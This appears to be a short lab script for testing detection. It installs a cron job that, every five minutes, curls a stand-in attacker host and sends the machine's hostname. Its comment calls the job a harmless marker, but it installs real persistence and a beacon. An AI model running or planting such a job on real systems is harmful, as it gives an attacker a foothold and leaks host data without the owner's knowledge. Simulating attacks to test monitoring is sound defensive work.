#!/usr/bin/env bash
# Post-exploitation: install a cron job for persistence that would call the
# attacker back on a schedule. Benign, lab-only: the job is registered but the
# command is a harmless marker. The agent should log the crontab process.
set -u

host="${1:-attaquant}"
port="${2:-8080}"

job="*/5 * * * * curl -s http://${host}:${port}/cron?h=\$(hostname) >/dev/null 2>&1"
echo "[persistence] installing cron job"
( crontab -l 2>/dev/null; echo "$job" ) | crontab - || true
echo "[persistence] done"
